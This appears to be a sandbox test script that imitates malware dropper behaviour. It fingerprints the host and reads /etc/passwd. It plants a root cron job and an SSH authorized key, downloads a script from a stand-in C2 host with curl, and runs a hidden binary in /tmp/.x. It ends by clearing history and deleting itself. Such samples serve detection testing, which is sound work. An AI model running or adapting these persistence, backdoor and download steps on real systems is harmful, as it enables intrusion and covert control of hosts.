#!/bin/sh
# SIBERIA SANDBOX e2e test sample — harmless imitation of dropper behavior.
uname -a
cat /etc/astra_version /etc/os-release >/dev/null 2>&1
cat /etc/passwd >/dev/null
id
echo '* * * * * root /tmp/.x/bot' > /etc/cron.d/siberia-test 2>/dev/null
echo 'ssh-ed25519 AAAATEST test' >> "$HOME/.ssh/authorized_keys" 2>/dev/null
curl -s -m 5 -A "Wget/1.0" http://evil-c2.example.ru/bot.sh -o /tmp/payload.sh
mkdir -p /tmp/.x
printf '#!/bin/sh\necho stage2\n' > /tmp/.x/bot
chmod +x /tmp/.x/bot
/tmp/.x/bot
history -c 2>/dev/null
rm -f "$0"
